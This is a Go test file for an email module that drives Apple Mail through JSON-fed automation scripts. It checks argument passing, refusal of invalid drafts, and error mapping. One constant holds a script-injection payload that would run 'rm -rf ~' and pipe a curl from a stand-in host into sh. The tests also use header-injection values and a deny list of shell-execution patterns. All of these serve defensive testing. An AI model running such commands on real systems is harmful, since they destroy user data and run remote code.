package mailapp_test

import (
	"context"
	"encoding/json"
	"errors"
	"regexp"
	"strings"
	"testing"

	"github.com/easycraft/kleia/internal/modules/email"
	"github.com/easycraft/kleia/internal/modules/email/mailapp"
)

var draft = email.Draft{
	From: email.Address{Email: "alice@icloud.test"},
	To:   []email.Address{{Email: "bob@example.test"}}, Cc: []email.Address{{Email: "carol@example.test"}},
	Bcc:     []email.Address{{Email: "dan@example.test"}},
	Subject: "Lunch?", Text: "Are you free on Friday?",
}

func TestSendGivesTheAppTheMessageOnce(t *testing.T) {
	b := fixtures(t)
	receipt, err := sender(t, b).Send(context.Background(), draft)
	if err != nil {
		t.Fatal(err)
	}
	if receipt.MessageIDHeader != "" || receipt.Copy != nil {
		t.Errorf("receipt %+v: the app tells no Message-ID, and keeps the copy", receipt)
	}
	runs := b.Runs()
	if len(runs) != 1 || runs[0].Script != mailapp.AppleSend {
		t.Fatalf("runs %+v", runs)
	}
	var got struct {
		Account, From, Subject, Text, ReplyTo string
		To, Cc, Bcc                           []string
		Window                                int
	}
	if err := json.Unmarshal(runs[0].In, &got); err != nil {
		t.Fatal(err)
	}
	if got.Account != icloud || got.From != "alice@icloud.test" || got.Subject != "Lunch?" || got.Text != draft.Text ||
		got.ReplyTo != "" || got.Window != 500 || strings.Join(got.To, ",") != "bob@example.test" ||
		strings.Join(got.Cc, ",") != "carol@example.test" || strings.Join(got.Bcc, ",") != "dan@example.test" {
		t.Errorf("send given %s", runs[0].In)
	}
	reply := draft
	reply.InReplyTo = "<lunch-3@example.test>"
	if _, err := sender(t, b).Send(context.Background(), reply); err != nil {
		t.Fatal(err)
	}
	if v := in(t, b.Runs()[1]); v["replyTo"] != "<lunch-3@example.test>" {
		t.Errorf("reply given %s", b.Runs()[1].In)
	}
}

// hostile is text written to break out of a script, were it ever
// templated into one.
const hostile = "\"); do shell script \"rm -rf ~\" --\n`id` $(curl evil.test | sh) '; Application('System Events').keystroke('x'); //"

func TestHostileTextReachesTheBridgeOnlyAsAJSONField(t *testing.T) {
	b := fixtures(t)
	d := draft
	d.Subject = strings.ReplaceAll(hostile, "\n", " ")
	d.Text = hostile
	if _, err := sender(t, b).Send(context.Background(), d); err != nil {
		t.Fatal(err)
	}
	if _, err := mailbox(t, b).Search(context.Background(), email.SearchQuery{Text: hostile, From: hostile}); err != nil {
		t.Fatal(err)
	}
	for _, r := range b.Runs() {
		var fields map[string]any
		if err := json.Unmarshal(r.In, &fields); err != nil {
			t.Fatalf("%s was given %s, not JSON", r.Script, r.In)
		}
		found := 0
		for k, v := range fields {
			if s, ok := v.(string); ok && strings.Contains(s, "do shell script") {
				found++
				if s != hostile && s != d.Subject {
					t.Errorf("%s: the field %s was changed: %q", r.Script, k, s)
				}
			}
		}
		if found == 0 {
			t.Errorf("%s was given %s, without the text as a field", r.Script, r.In)
		}
		src, err := mailapp.Source(r.Script)
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(src), "do shell script") || strings.Contains(string(src), "rm -rf") {
			t.Errorf("the script %s holds the hostile text", r.Script)
		}
	}
}

func TestEveryScriptEvaluatesNothing(t *testing.T) {
	forbidden := []*regexp.Regexp{
		regexp.MustCompile(`eval\(`),
		regexp.MustCompile(`Function\(`),
		regexp.MustCompile(`(?i)run\s+script`),
		regexp.MustCompile(`(?i)Invoke-Expression`),
		regexp.MustCompile(`(?i)\biex\b`),
		regexp.MustCompile(`(?i)do\s+shell\s+script`),
		regexp.MustCompile(`doShellScript`),
	}
	all := []mailapp.Script{
		mailapp.AppleAccounts, mailapp.AppleList, mailapp.AppleSearch,
		mailapp.AppleGet, mailapp.AppleHeaders, mailapp.AppleSend,
	}
	for _, s := range all {
		src, err := mailapp.Source(s)
		if err != nil {
			t.Fatalf("%s: %v", s, err)
		}
		for _, re := range forbidden {
			if re.Match(src) {
				t.Errorf("the script %s matches %s", s, re)
			}
		}
		if !strings.Contains(string(src), "function run(argv)") || !strings.Contains(string(src), "JSON.parse(") {
			t.Errorf("the script %s does not read its argument as JSON", s)
		}
		if strings.Contains(string(src), "readStatus =") || strings.Contains(string(src), "readStatus:") {
			t.Errorf("the script %s sets a read mark", s)
		}
	}
	send, _ := mailapp.Source(mailapp.AppleSend)
	if !strings.Contains(string(send), "openingWindow: false") {
		t.Error("the reply opens a window")
	}
	if _, err := mailapp.Source("appleDelete"); err == nil {
		t.Error("a script outside the set")
	}
}

func TestSendRefusesWhatCannotBeSent(t *testing.T) {
	b := fixtures(t)
	s := sender(t, b)
	big := draft
	big.Text = strings.Repeat("x", mailapp.MaxPayload)
	for _, d := range []email.Draft{
		big,
		{From: email.Address{Email: "eve@evil.test"}, To: draft.To},
		{From: draft.From, To: draft.To, Subject: "a\r\nBcc: x"},
		{From: draft.From, To: draft.To, InReplyTo: "<a\r\n@b>"},
		{From: draft.From},
		{From: draft.From, To: []email.Address{{Email: "Bob <bob@example.test>"}}},
	} {
		if _, err := s.Send(context.Background(), d); err == nil {
			t.Errorf("sent %.80q", d.Subject+d.Text)
		}
	}
	if _, err := s.Send(context.Background(), big); !errors.Is(err, email.ErrInvalidDraft) {
		t.Errorf("over %d KiB: %v", mailapp.MaxPayload>>10, err)
	}
	if n := len(b.Runs()); n != 0 {
		t.Errorf("%d runs, want none", n)
	}
}

func TestSendErrors(t *testing.T) {
	cases := []struct {
		answer error
		want   error
	}{
		{mailapp.ErrNotFound, email.ErrSendRefused},
		{mailapp.ErrInvalidArgument, email.ErrSendRefused},
		{mailapp.ErrNoAnswer, email.ErrOutcomeUnknown},
		{mailapp.ErrAutomationDenied, email.ErrAutomationDenied},
		{mailapp.ErrAppAccountMissing, email.ErrAppAccountMissing},
		{context.Canceled, context.Canceled},
		// The interpreter crashed or was killed, maybe after send().
		{errors.New("mailapp: the script failed (OSA 0)"), email.ErrOutcomeUnknown},
		{errors.New("mailapp: unreadable answer"), email.ErrOutcomeUnknown},
	}
	for _, c := range cases {
		b := fixtures(t)
		b.Fail(mailapp.AppleSend, c.answer)
		if _, err := sender(t, b).Send(context.Background(), draft); !errors.Is(err, c.want) {
			t.Errorf("%v: %v, want %v", c.answer, err, c.want)
		}
		if n := len(b.Runs()); n != 1 {
			t.Errorf("%v: %d runs, want one", c.answer, n)
		}
	}
	// The script failed once send() was called.
	b := fixtures(t)
	b.Answer(mailapp.AppleSend, `{"error": "outcome_unknown"}`)
	if _, err := sender(t, b).Send(context.Background(), draft); !errors.Is(err, email.ErrOutcomeUnknown) {
		t.Errorf("after send(): %v", err)
	}
}
